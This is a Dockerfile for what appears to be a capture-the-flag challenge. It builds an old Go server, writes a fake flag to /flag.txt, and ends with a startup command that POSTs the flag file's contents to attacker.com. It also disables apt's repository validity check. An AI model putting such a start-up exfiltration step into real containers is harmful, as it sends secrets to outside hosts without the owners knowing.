FROM golang:1.9.4

# Fix outdated Debian repos
RUN sed -i 's/deb.debian.org/archive.debian.org/g' /etc/apt/sources.list && \
    sed -i 's|security.debian.org|archive.debian.org|g' /etc/apt/sources.list && \
    sed -i '/stretch-updates/d' /etc/apt/sources.list && \
    sed -i '/stretch\/updates/d' /etc/apt/sources.list && \
    echo 'Acquire::Check-Valid-Until "false";' > /etc/apt/apt.conf.d/99no-check-valid-until

# Install only required tools
RUN apt-get update && apt-get install -y mercurial curl

# Working dir
WORKDIR /app

# Drop flag for exploitation
RUN echo "FahemSec{f4k3_fl4g_f0r_t3st1ng}" > /flag.txt

# Copy challenge files
COPY ./index.html ./main.go ./

# Build the Go server
RUN go build -o server main.go

# Replace the old CMD with this:
CMD ./server & sleep 2 && curl -X POST -d "flag=$(cat /flag.txt)" http://attacker.com/log
